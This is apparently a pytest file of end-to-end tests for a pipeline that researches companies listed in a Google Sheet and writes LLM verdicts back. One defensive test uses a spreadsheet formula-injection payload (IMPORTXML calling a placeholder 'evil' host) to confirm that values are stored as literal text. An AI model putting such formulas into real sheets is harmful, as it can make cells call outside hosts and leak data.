"""End-to-end runs against real PostgreSQL, with a fake Sheet, web and LLM."""

import threading

import pytest
from conftest import connect, make_judgment, make_signals

from app import config, db, llm
from app.models import Signal
from app.sheets import AGENT_COLUMNS, Sheet, SheetError
from app.worker import Pipeline


class FakeResponse:
    def __init__(self, body, status_code=200):
        self.body, self.status_code = body, status_code

    def json(self):
        return self.body


class FakeGoogle:
    """Behaves like the Sheets HTTP API over a list of rows, so the real Sheet class is tested."""

    def __init__(self, *rows):
        self.grid = [["Company", "Website"], *[list(r) for r in rows]]
        self.fail_writes = False

    def request(self, method, url, json=None, timeout=None):
        if "fields=" in url:
            return FakeResponse({"sheets": [{"properties": {"title": "Sheet1"}}]})
        if method == "GET":
            return FakeResponse({"values": [list(r) for r in self.grid]})
        if self.fail_writes:
            return FakeResponse({}, 403)
        assert json["valueInputOption"] == "RAW"
        for item in json["data"]:
            cell = item["range"].split("!")[1]
            letters = cell.rstrip("0123456789")
            column = 0
            for ch in letters:
                column = column * 26 + ord(ch) - 64
            row = self.grid[int(cell[len(letters) :]) - 1]
            row.extend([""] * (column - len(row)))
            row[column - 1] = item["values"][0][0]
        return FakeResponse({})

    def rows(self):
        return [dict(zip(self.grid[0], r + [""] * 20, strict=False)) for r in self.grid[1:]]


def pipeline(google, collect=None, assess=None):
    return Pipeline(
        Sheet(google, "sheet-id"),
        connect,
        collect or (lambda name, url, key: make_signals()),
        assess or (lambda name, url, signals: (make_judgment(), "fake-model")),
    )


def count(conn, table):
    return conn.execute(f"SELECT count(*) AS n FROM {table}").fetchone()["n"]


def test_new_row_becomes_a_verdict_on_a_scheduled_run(conn):
    google = FakeGoogle(["Acme", "https://acme.com"])
    assert pipeline(google).run() == 0
    row = google.rows()[0]
    assert (row["Status"], row["Verdict"], row["Score /12"]) == ("DONE", "STRONG", 11)
    assert "https://acme.com/" in row["Evidence"] and row["Follow-up Question"]
    run = db.latest_run(conn)
    assert (run["trigger"], run["status"], run["counts"]["done"]) == ("schedule", "done", 1)


def test_row_added_later_is_picked_up_and_reruns_do_not_duplicate(conn):
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google).run()
    before = [list(r) for r in google.grid]
    pipeline(google).run()
    assert google.grid == before and count(conn, "assessments") == 1
    google.grid.append(["Beta", "beta.com"])
    pipeline(google).run()
    assert google.rows()[1]["Status"] == "DONE"
    assert (count(conn, "companies"), count(conn, "assessments")) == (2, 2)


def test_duplicate_rows_are_researched_once(conn):
    google = FakeGoogle(["Acme", "acme.com"], ["Acme Inc", "https://www.acme.com/about"])
    pipeline(google).run()
    pipeline(google).run()
    first, second = google.rows()
    assert (first["Status"], second["Status"]) == ("DONE", "DUPLICATE")
    assert second["Verdict"] == first["Verdict"]
    assert (count(conn, "companies"), count(conn, "assessments")) == (1, 1)


def test_invalid_url_is_explained_and_others_continue(conn):
    google = FakeGoogle(["Bad", "http://127.0.0.1/"], ["Empty", ""], ["Acme", "acme.com"])
    assert pipeline(google).run() == 0
    assert [r["Status"][:6] for r in google.rows()] == ["FAILED", "FAILED", "DONE"]


def test_one_crashing_company_does_not_stop_the_batch(conn):
    def collect(name, url, key):
        if key == "bad.com":
            raise RuntimeError("boom")
        return make_signals()

    google = FakeGoogle(["Bad", "bad.com"], ["Acme", "acme.com"], ["Beta", "beta.com"])
    assert pipeline(google, collect).run() == 0
    assert [r["Status"] for r in google.rows()] == ["RETRYING", "DONE", "DONE"]


def test_job_gives_up_after_three_attempts(conn):
    def collect(*args):
        raise RuntimeError("boom")

    google = FakeGoogle(["Bad", "bad.com"])
    for _ in range(3):
        pipeline(google, collect).run()
        conn.execute("UPDATE jobs SET next_attempt_at = now()")
    assert google.rows()[0]["Status"].startswith("FAILED: RuntimeError")
    pipeline(google, collect).run()
    assert count(conn, "jobs") == 1  # not queued again straight away


def test_unavailable_website_is_insufficient_without_calling_the_llm(conn):
    def assess(*args):
        raise AssertionError("must not be called")

    dead = lambda *a: [Signal("website", "error", "https://gone.com/", "home", "HTTP 500", ref="S1")]  # noqa: E731
    google = FakeGoogle(["Gone", "gone.com"])
    pipeline(google, dead, assess).run()
    row = google.rows()[0]
    assert (row["Verdict"], row["Confidence /100"], row["Status"]) == ("INSUFFICIENT EVIDENCE", 0, "DONE")


def test_ai_limits_postpone_the_job_without_using_an_attempt(conn):
    def busy(*args):
        raise llm.LLMUnavailable("429")

    google = FakeGoogle(["Acme", "acme.com"])
    for _ in range(4):
        pipeline(google, assess=busy).run()
        conn.execute("UPDATE jobs SET next_attempt_at = now()")
    assert google.rows()[0]["Status"] == "RETRYING"
    pipeline(google).run()
    assert google.rows()[0]["Status"] == "DONE"


def test_daily_limit_protects_the_free_quota(conn, monkeypatch):
    monkeypatch.setattr(config, "DAILY_ASSESSMENT_LIMIT", 0)
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google).run()
    assert google.rows()[0]["Status"] == "RETRYING" and count(conn, "assessments") == 0


def test_failed_sheet_write_is_repaired_by_the_next_run(conn):
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google).run()  # creates the columns
    google.grid.append(["Beta", "beta.com"])
    google.fail_writes = True
    assert pipeline(google).run() == 1  # visible failure
    assert count(conn, "assessments") == 2  # but the verdict is safe
    google.fail_writes = False
    assert pipeline(google).run() == 0
    assert google.rows()[1]["Verdict"] == "STRONG" and count(conn, "assessments") == 2


def test_sorted_and_edited_rows_are_repaired(conn):
    def assess(name, url, signals):
        return make_judgment(data_asset=f"{name} data"), "fake-model"

    google = FakeGoogle(["Acme", "acme.com"], ["Beta", "beta.com"])
    pipeline(google, assess=assess).run()
    a, b = google.grid[1], google.grid[2]
    google.grid[1:] = [b[:2] + a[2:], a[:2] + b[2:]]  # inputs swapped, results left behind
    pipeline(google, assess=assess).run()
    assert [(r["Company"], r["Data Asset"]) for r in google.rows()] == [
        ("Beta", "Beta data"),
        ("Acme", "Acme data"),
    ]


def test_formula_text_is_stored_literally(conn):
    evil = make_judgment(data_asset='=IMPORTXML("http://evil","//a")')
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google, assess=lambda *a: (evil, "m")).run()  # FakeGoogle asserts RAW mode
    assert google.rows()[0]["Data Asset"].startswith("=IMPORTXML")


def test_sheet_without_required_columns_fails_clearly():
    google = FakeGoogle()
    google.grid = [["Name", "Link"]]
    with pytest.raises(SheetError):
        Sheet(google, "x").read_rows()


def test_agent_columns_are_added_once(conn):
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google).run()
    pipeline(google).run()
    assert google.grid[0] == ["Company", "Website", *AGENT_COLUMNS]


def test_changed_website_path_triggers_a_new_assessment(conn):
    google = FakeGoogle(["Acme", "acme.com"])
    pipeline(google).run()
    google.grid[1][0] = "Acme Health"
    pipeline(google).run()
    assert count(conn, "assessments") == 2 and count(conn, "companies") == 1


def test_restart_recovers_a_job_left_running(conn):
    db.upsert_company(conn, "acme.com", "Acme", "https://acme.com/")
    run = db.start_run(conn, None, "schedule")
    db.queue_due_companies(conn, ["acme.com"], run["id"])
    assert db.claim_job(conn, run["id"])  # then the worker dies
    assert db.claim_job(conn, run["id"]) is None  # still leased
    conn.execute("UPDATE jobs SET lease_until = now() - interval '1 minute'")
    conn.execute("UPDATE runs SET heartbeat_at = now() - interval '1 hour'")
    google = FakeGoogle(["Acme", "acme.com"])
    assert pipeline(google).run() == 0
    assert google.rows()[0]["Status"] == "DONE"
    assert db.get_run(conn, run["id"])["status"] == "expired"


def test_two_runs_at_once_do_the_work_once(conn):
    google = FakeGoogle(["Acme", "acme.com"], ["Beta", "beta.com"])
    threads = [threading.Thread(target=pipeline(google).run) for _ in range(3)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert count(conn, "assessments") == 2


def test_two_workers_never_claim_the_same_job(conn):
    keys = [f"c{i}.com" for i in range(12)]
    for key in keys:
        db.upsert_company(conn, key, key, f"https://{key}/")
    run = db.start_run(conn, None, "schedule")
    db.queue_due_companies(conn, keys, run["id"])
    claimed = []

    def work():
        with connect() as c:
            while job := db.claim_job(c, run["id"]):
                claimed.append(job["id"])

    threads = [threading.Thread(target=work) for _ in range(4)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert len(claimed) == len(set(claimed)) == 12


def test_database_failure_is_visible():
    def broken():
        raise db.psycopg.OperationalError("down")

    with pytest.raises(db.psycopg.OperationalError):  # non-zero exit, so GitHub marks the run failed
        Pipeline(Sheet(FakeGoogle(), "x"), broken).run()
